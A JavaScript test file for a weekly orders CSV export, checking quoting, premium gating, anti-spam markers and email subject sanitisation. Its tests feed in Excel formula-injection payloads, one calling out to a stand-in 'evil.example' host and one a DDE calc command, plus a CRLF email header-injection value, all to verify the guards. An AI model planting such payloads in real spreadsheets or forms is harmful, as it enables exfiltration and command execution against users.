// W8 — weekly orders CSV export: RFC 4180 + BOM, Excel formula-injection
// guard, premium gate, anti-spam marker, silent empty week, attachment shape
// and a newest-first order scan. Firestore behaviour comes from the
// Timestamp-faithful model (tests/helpers/mock-firestore.js).
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { mockFirestore } from './helpers/mock-firestore.js';

const mocks = vi.hoisted(() => ({
  db: null,
  sendEmail: vi.fn(async () => ({ ok: true })),
  auth: { getUser: vi.fn(async () => ({ email: 'owner@example.com' })) }
}));

vi.mock('../api/lib/firebase-admin.js', () => ({
  FieldValue: { serverTimestamp: () => 'server-ts', increment: (v) => ({ increment: v }) },
  getFirebaseAuth: () => mocks.auth
}));
vi.mock('../api/lib/email-sender.js', () => ({
  emailProviderConfigured: vi.fn(() => true),
  sendEmail: (...args) => mocks.sendEmail(...args)
}));

const {
  EXPORT_MIN_SPACING_MS, EXPORT_ORDERS_SCAN_LIMIT, buildOrdersCsv, csvCell, exportEligible,
  safeEmailSubject, sendWeeklyOrdersExport
} = await import('../api/lib/order-export.js');

const DAY = 24 * 60 * 60 * 1000;
const now = Date.parse('2026-11-16T15:00:00.000Z'); // a Monday
const future = new Date(now + 200 * DAY).toISOString();

function premiumStore(overrides = {}) {
  return { userId: 'owner-1', name: 'Mi Tienda', defaultLocale: 'es', currency: 'MXN',
    plan: 'premium', premiumUntil: future, ...overrides };
}

function exportDb({ store = premiumStore(), orders = {} } = {}) {
  const initial = { 'stores/st_1': store };
  for (const [id, order] of Object.entries(orders)) initial[`orders/${id}`] = { storeId: 'st_1', ...order };
  return mockFirestore(initial);
}

const weekOrder = (overrides = {}) => ({
  createdAt: new Date(now - 2 * DAY), status: 'pending', total: 150, currency: 'MXN',
  items: [{ name: 'Cafe de olla', quantity: 2 }], orderNumber: 'PED-1',
  paymentMethod: 'whatsapp', deliveryType: 'pickup', customerName: 'Ana', ...overrides
});

describe('orders CSV builder', () => {
  it('emits a UTF-8 BOM and the pinned header', () => {
    const csv = buildOrdersCsv([]);
    expect(csv.charCodeAt(0)).toBe(0xFEFF);
    expect(csv).toContain('orderNumber,createdAt,status,paymentMethod,deliveryType,customerName,customerPhone,customerEmail,items,total,currency');
  });

  it('quotes RFC 4180 cells and doubles embedded quotes', () => {
    expect(csvCell('plain')).toBe('plain');
    expect(csvCell('a,b')).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell('line1\nline2')).toBe('"line1\nline2"');
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
    expect(csvCell(150)).toBe('150');
  });

  it('neutralizes Excel formulas BEFORE quoting — quotes alone do not stop "=1+1,2"', () => {
    for (const cell of ['=SUM(A1)', '+CMD', '-1', '@x', '=1+1,2', '=HYPERLINK("http://evil","x")']) {
      // Excel reads the cell as text: an apostrophe precedes the trigger,
      // inside any RFC 4180 quoting.
      expect(/^"?'[=+\-@]/.test(csvCell(cell)), `${cell} → ${csvCell(cell)}`).toBe(true);
    }
    // The dangerous case: a comma forces RFC 4180 quoting, and a cell that is
    // ONLY quoted is still evaluated by Excel. The apostrophe must come first.
    expect(csvCell('=1+1,2')).toBe(`"'=1+1,2"`);
    // Leading tab / CR are formula triggers too (a tab needs no RFC 4180
    // quoting; a CR does).
    expect(csvCell('\t=cmd')).toBe(`'\t=cmd`);
    expect(csvCell('\r=cmd')).toBe('"\'\r=cmd"');
  });

  it('serializes items and reads a Timestamp createdAt', () => {
    const db = mockFirestore({ 'orders/o1': weekOrder() });
    const csv = buildOrdersCsv([db.docs.get('orders/o1')]);
    expect(csv).toContain('PED-1');
    expect(csv).toContain(new Date(now - 2 * DAY).toISOString());
    expect(csv).toContain('Cafe de olla x2');
    expect(csv).toContain('150');
  });

  it('runs the formula guard over customer-typed columns of a real row', () => {
    const csv = buildOrdersCsv([weekOrder({
      customerName: '=IMPORTXML("http://evil.example/x","//a")',
      items: [{ name: '+CMD|\' /C calc\'!A0', quantity: 1 }],
      customerNotes: '@SUM(1)'
    })]);
    expect(csv).toContain(`'=IMPORTXML(""http://evil.example/x"",""//a"")`);
    expect(csv).toContain(`'+CMD|' /C calc'!A0 x1`);
    // The formula never sits right after the opening quote of a cell.
    expect(csv).not.toMatch(/,"[=+\-@]/);
  });
});

describe('subject lines built from merchant-editable names', () => {
  it('stays one bounded line', () => {
    expect(safeEmailSubject('Mi Tienda')).toBe('Mi Tienda');
    expect(safeEmailSubject('Mi\r\nTienda\nBcc: x@y.z')).toBe('Mi Tienda Bcc: x@y.z');
    expect(safeEmailSubject('   ')).toBe('');
    expect(safeEmailSubject('x'.repeat(500))).toHaveLength(120);
    expect(safeEmailSubject(undefined, 'Tu negocio')).toBe('Tu negocio');
  });
});

describe('export eligibility (premium + anti-spam marker)', () => {
  it('rejects free and expired-premium stores', () => {
    expect(exportEligible({ userId: 'u' }, now)).toBe(false);
    expect(exportEligible({ plan: 'premium', premiumUntil: '2026-01-01T00:00:00.000Z' }, now)).toBe(false);
  });

  it('accepts active premium without a marker and blocks re-sends inside the window (marker as Timestamp)', () => {
    expect(exportEligible(premiumStore(), now)).toBe(true);
    const asStored = (date) => mockFirestore({ 'stores/st_1': { export: { lastSentAt: date } } }).docs.get('stores/st_1').export.lastSentAt;
    expect(exportEligible({ ...premiumStore(), export: { lastSentAt: asStored(new Date(now - 2 * DAY)) } }, now)).toBe(false);
    expect(exportEligible({ ...premiumStore(), export: { lastSentAt: asStored(new Date(now - EXPORT_MIN_SPACING_MS - 1000)) } }, now)).toBe(true);
  });
});

describe('weekly export send', () => {
  beforeEach(() => {
    mocks.sendEmail.mockClear();
    mocks.sendEmail.mockResolvedValue({ ok: true });
    mocks.auth.getUser.mockClear();
    mocks.auth.getUser.mockResolvedValue({ email: 'owner@example.com' });
  });
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.restoreAllMocks();
  });

  it('emails the CSV as an attachment and marks the anti-spam window', async () => {
    mocks.db = exportDb({ orders: { o1: weekOrder(), o2: weekOrder({ orderNumber: 'PED-2', total: 90 }) } });
    const result = await sendWeeklyOrdersExport(mocks.db, premiumStore(), { storeId: 'st_1', now });
    expect(result).toMatchObject({ sent: true, rows: 2, results: { email: 'sent' } });
    expect(mocks.sendEmail).toHaveBeenCalledTimes(1);
    const payload = mocks.sendEmail.mock.calls[0][0];
    expect(payload.to).toBe('owner@example.com');
    expect(payload.subject).toBe('Exportación semanal de pedidos — Mi Tienda');
    expect(payload.attachments).toHaveLength(1);
    expect(payload.attachments[0].filename).toBe(`pedidos-${new Date(now).toISOString().slice(0, 10)}.csv`);
    expect(payload.attachments[0].contentType).toContain('text/csv');
    const csv = payload.attachments[0].content.toString('utf8');
    expect(csv.charCodeAt(0)).toBe(0xFEFF);
    expect(csv).toContain('PED-1');
    expect(csv).toContain('PED-2');
    // Oldest first inside the file, whatever the scan order.
    expect(csv.indexOf('PED-1')).toBeLessThan(csv.indexOf('PED-2'));
    expect(mocks.db.docs.get('stores/st_1').export.lastSentAt.toMillis()).toBe(now);
  });

  it('scans the store\'s NEWEST orders: a store with more lifetime orders than the scan limit still gets its week', async () => {
    const orders = {};
    for (let index = 0; index < EXPORT_ORDERS_SCAN_LIMIT + 50; index++) {
      orders[`a${String(index).padStart(4, '0')}`] = weekOrder({ createdAt: new Date(now - (30 + index % 200) * DAY), orderNumber: `OLD-${index}` });
    }
    for (let index = 0; index < 3; index++) orders[`z${index}`] = weekOrder({ orderNumber: `NEW-${index}` });
    mocks.db = exportDb({ orders });
    const result = await sendWeeklyOrdersExport(mocks.db, premiumStore(), { storeId: 'st_1', now });
    expect(result.rows).toBe(3);
    const csv = mocks.sendEmail.mock.calls[0][0].attachments[0].content.toString('utf8');
    expect(csv).not.toContain('OLD-');
  });

  it('stays silent for a week with zero orders and burns no marker', async () => {
    mocks.db = exportDb();
    const result = await sendWeeklyOrdersExport(mocks.db, premiumStore(), { storeId: 'st_1', now });
    expect(result).toEqual({ sent: false, reason: 'no_data' });
    expect(mocks.sendEmail).not.toHaveBeenCalled();
    expect(mocks.db.docs.get('stores/st_1').export).toBeUndefined();
  });

  it('refuses non-premium stores before any read or send', async () => {
    const store = { userId: 'owner-1', email: 'o@x.com' };
    mocks.db = exportDb({ store, orders: { o1: weekOrder() } });
    expect(await sendWeeklyOrdersExport(mocks.db, store, { storeId: 'st_1', now })).toEqual({ sent: false, reason: 'not_eligible' });
    expect(mocks.sendEmail).not.toHaveBeenCalled();
  });

  it('marks the window even when the send failed (no double-send on re-run)', async () => {
    mocks.sendEmail.mockResolvedValueOnce({ ok: false, error: 'smtp down' });
    mocks.db = exportDb({ orders: { o1: weekOrder() } });
    const result = await sendWeeklyOrdersExport(mocks.db, premiumStore(), { storeId: 'st_1', now });
    expect(result).toMatchObject({ sent: false, results: { email: 'failed' } });
    expect(mocks.db.docs.get('stores/st_1').export.lastSentAt.toMillis()).toBe(now);
    expect([...mocks.db.docs.values()].some((doc) => doc?.kind === 'orders_export' && doc.error === 'smtp down')).toBe(true);
  });

  it('keeps a header-breaking store name out of the subject', async () => {
    const store = premiumStore({ name: 'Mi Tienda\r\nBcc: x@y.z' });
    mocks.db = exportDb({ store, orders: { o1: weekOrder() } });
    await sendWeeklyOrdersExport(mocks.db, store, { storeId: 'st_1', now });
    const subject = mocks.sendEmail.mock.calls[0][0].subject;
    expect(subject).not.toMatch(/[\r\n]/);
    expect(subject).toBe('Exportación semanal de pedidos — Mi Tienda Bcc: x@y.z');
  });
});
